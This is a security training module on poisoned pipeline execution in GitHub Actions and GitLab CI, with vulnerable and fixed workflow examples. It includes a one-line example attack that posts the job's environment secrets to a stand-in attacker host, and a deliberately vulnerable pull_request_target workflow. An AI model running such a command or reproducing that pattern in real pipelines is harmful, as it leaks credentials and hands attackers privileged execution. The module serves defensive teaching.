---
title: "Poisoned pipelines"
order: 5
level: pipeline-threats
summary: "SEC-4: how an attacker who can only touch the repository makes the pipeline run their code: direct, indirect and public PPE, with vulnerable and fixed workflows."
topics: ["poisoned pipeline execution", "pull_request_target", "GitLab CI"]
takeaways:
  - "PPE needs only repo access: the pipeline file and the files it calls live in the repo and run unreviewed."
  - "Direct PPE edits the workflow file; indirect PPE edits what it calls, like a `Makefile` or a test script."
  - "Keep powerful credentials away from unreviewed code with environments, protected variables and OIDC trust rules."
  - "Split by trust: a secret-free test job on every change, a deploy job only after merge."
  - "`pull_request_target` has secrets and a write token, so never check out or run the PR's code in it."
---

## The pipeline is code from the repository

The attacker in this module has **no access to the CI system**. They can only change files in the repository, or propose changes. That is enough, because the pipeline definition and everything it runs live in the repository, and a pipeline triggered by a push or a pull request runs *unreviewed* code by design. OWASP calls this **poisoned pipeline execution** (PPE): the job runs with its own identity, but with the attacker's commands.

<figure class="flow" style="--w: 764px">
  <svg viewBox="-2 -2 764 314" role="img" aria-label="Three amber boxes on the left: edit the workflow file (direct PPE), edit a Makefile, script or test config (indirect PPE), open a pull request from a fork (public PPE). Each has an arrow into the CI job in the middle. An arrow from the CI job leads to a grey box on the right: secrets, token and deploy rights.">
    <defs><marker id="ppe-head" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path class="head" d="M0 0L10 5L0 10z" /></marker></defs>
    <g class="node node--call"><rect x="0" y="18" width="260" height="56" rx="8" /><text x="130" y="36.5">D-PPE: edit the</text><text x="130" y="55.5">workflow file</text></g>
    <g class="node node--call"><rect x="0" y="124" width="260" height="56" rx="8" /><text x="130" y="142.5">I-PPE: edit Makefile,</text><text x="130" y="161.5">script or test config</text></g>
    <g class="node node--call"><rect x="0" y="230" width="260" height="56" rx="8" /><text x="130" y="248.5">3PE: pull request</text><text x="130" y="267.5">from a fork</text></g>
    <g class="node node--proc"><rect x="340" y="115" width="130" height="80" rx="8" /><text x="405" y="155">CI job</text></g>
    <g class="node node--muted"><rect x="560" y="105" width="200" height="100" rx="8" /><text x="660" y="136">secrets</text><text x="660" y="155">token</text><text x="660" y="174">deploy rights</text></g>
    <path class="edge" d="M260 46 L300 46 L300 135 L340 135" marker-end="url(#ppe-head)" />
    <path class="edge" d="M260 152 L340 152" marker-end="url(#ppe-head)" />
    <path class="edge" d="M260 258 L300 258 L300 175 L340 175" marker-end="url(#ppe-head)" />
    <path class="edge" d="M470 155 L560 155" marker-end="url(#ppe-head)" />
  </svg>
  <figcaption>Three ways in, one place to land: the job's identity</figcaption>
</figure>

| Type | Attacker needs | What they change |
|---|---|---|
| **Direct (D-PPE)** | write access to a branch, or a pull request whose version of the CI file is used | the pipeline file itself: `.github/workflows/*.yml`, `.gitlab-ci.yml`, `Jenkinsfile` |
| **Indirect (I-PPE)** | the same, but the pipeline file is protected (read from the default branch, from another repository, or from the CI system) | a file the pipeline *calls*: `Makefile`, a shell script, test code, a linter or scanner config that loads plugins |
| **Public (3PE)** | nothing: anyone can open a pull request on a public repository | either of the above, through a pull request from a fork |

## Direct PPE

A workflow that runs on every push and has a repository-wide cloud secret:

```yaml
{% raw %}# vulnerable
on: push
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@<full-40-char-commit-sha>   # v7.x.y
      - run: ./build.sh
        env:
          AWS_ACCESS_KEY_ID: ${{ secrets.AWS_ACCESS_KEY_ID }}
          AWS_SECRET_ACCESS_KEY: ${{ secrets.AWS_SECRET_ACCESS_KEY }}{% endraw %}
```

The attack is two commits long: create a branch, add `- run: curl -d "$(env)" https://attacker.example` to the workflow file, push. The push event starts a run that reads the workflow **from the branch the attacker just pushed**. No review, no merge. The same works from a compromised developer account or a stolen token.

What stops it is not a better `if`, but making sure the powerful credentials are **not available to code that has not been reviewed**:

- Put the secret in an **environment** that only allows deployments from `main` (and, if you like, requires approval). A workflow on any other branch cannot read it.
- Prefer OIDC to stored keys, with a cloud trust rule that accepts only the protected branch or environment. The next section shows it.
- Give unreviewed code a job with `permissions: contents: read` and no secrets. It can still run tests.
- Protect the files: `CODEOWNERS` on `.github/workflows/`, so a change needs an owner's review.

In GitLab the same pair is **protected variables** (only exposed to pipelines on protected branches and tags) and **protected environments**, plus a job that runs only where the code is trusted:

```yaml
deploy:
  stage: deploy
  environment: production        # protected environment
  rules:
    - if: $CI_COMMIT_REF_PROTECTED == "true"
  script:
    - ./deploy.sh                # uses variables marked "protected"
```

## Indirect PPE

Teams that learn about D-PPE often move the pipeline file to a protected place: the default branch, a central templates repository, or the CI server. Good. The job still runs `make test`, and `make` runs whatever the pull request's `Makefile` says.

```yaml
# .gitlab-ci.yml is centrally controlled, but the repository still supplies the commands
include:
  - project: acme/ci-templates
    ref: v3.2.0                  # pin to a tag or commit
    file: /build.yml
test:
  script:
    - make test                  # runs the Makefile from the merge request
```

Files that act as code in a pipeline: `Makefile`, `package.json` scripts, `setup.py`, test files and fixtures, Dockerfiles, `pre-commit` hooks and linter configs that load plugins, `.env` files that a script sources. The fixes are the same as for D-PPE, one level down:

| Fix | How |
|---|---|
| Split by trust | a **test job** that runs on every change has no secrets and a read-only token; a **deploy job** runs only after merge, from reviewed code |
| Own the build commands | `CODEOWNERS` for `Makefile`, `scripts/`, CI config and test infrastructure; review them as production code |
| Fix the toolchain | pin what the scanner or linter loads; do not let a repository config pull an arbitrary URL |
| Do not trust the branch | the privileged job checks out the **merge commit on the default branch**, not the pull request head |

## Public PPE and `pull_request_target`

On a public repository anyone can propose a change. GitHub makes this safe by default: a `pull_request` workflow from a **fork** runs with a read-only token and **no secrets**. The danger starts when someone wants a feature that needs secrets (labelling, commenting, publishing a preview) and reaches for `pull_request_target`. That trigger runs the workflow from the **base** repository, with secrets and a write token. It is safe only as long as it never runs code from the pull request.

```yaml
{% raw %}# vulnerable: the "pwn request" - privileged context, attacker's code
on: pull_request_target
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@<full-40-char-commit-sha>   # v7.x.y
        with:
          ref: ${{ github.event.pull_request.head.sha }}   # the fork's code
      - run: npm ci && npm test                            # runs it, with secrets{% endraw %}
```

The fix is two workflows. The unprivileged one runs the code, the privileged one only handles its **result as data**:

```yaml
{% raw %}# pr-build.yml: runs fork code, read-only, no secrets
on: pull_request
permissions:
  contents: read
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@<full-40-char-commit-sha>   # v7.x.y
        with: { persist-credentials: false }
      - run: npm ci --ignore-scripts && npm test
      - run: echo "${{ github.event.number }}" > pr-number.txt
      - uses: actions/upload-artifact@<full-40-char-commit-sha>   # v7.x.y
        with: { name: result, path: pr-number.txt }{% endraw %}
```

```yaml
{% raw %}# pr-comment.yml: privileged, never checks out or runs PR code
on:
  workflow_run:
    workflows: ["pr-build"]
    types: [completed]
permissions:
  actions: read
  pull-requests: write
jobs:
  comment:
    runs-on: ubuntu-latest
    if: github.event.workflow_run.conclusion == 'success'
    steps:
      - uses: actions/download-artifact@<full-40-char-commit-sha>   # v8.x.y
        with:
          name: result
          run-id: ${{ github.event.workflow_run.id }}
          github-token: ${{ github.token }}
      - run: |
          n=$(cat pr-number.txt)
          [[ "$n" =~ ^[0-9]+$ ]] || exit 1        # treat the artifact as hostile input
          echo "would comment on PR $n"{% endraw %}
```

Rules that go with it:

- In a `pull_request_target`, `workflow_run` or `issue_comment` workflow, **never check out, build or run code from the pull request**, and never trust the content of an artifact it produced.
- In the repository's Actions settings, require **approval before workflows run for outside collaborators** (for all of them, not only first-timers, if the repository holds anything valuable).
- Never use **self-hosted runners** on a public repository: a pull request is arbitrary code on your machine (the PBAC module).
- Do not run public and private projects on the same CI instance with shared secrets. On GitLab, pipelines for merge requests from forks run in the fork's context unless you deliberately allow them in the parent project; keep that allowance off unless the parent's variables are protected.

> **Note:** untrusted *text* is a second way to the same place: a pull request title that ends up inside a `run:` line is code. That is the next module.

> **Key idea:** the pipeline runs whatever the repository says, so keep secrets away from unreviewed code: protected branches, environments and variables for the powerful jobs, a secret-free job for everything else, and never run a pull request's code in a privileged trigger.
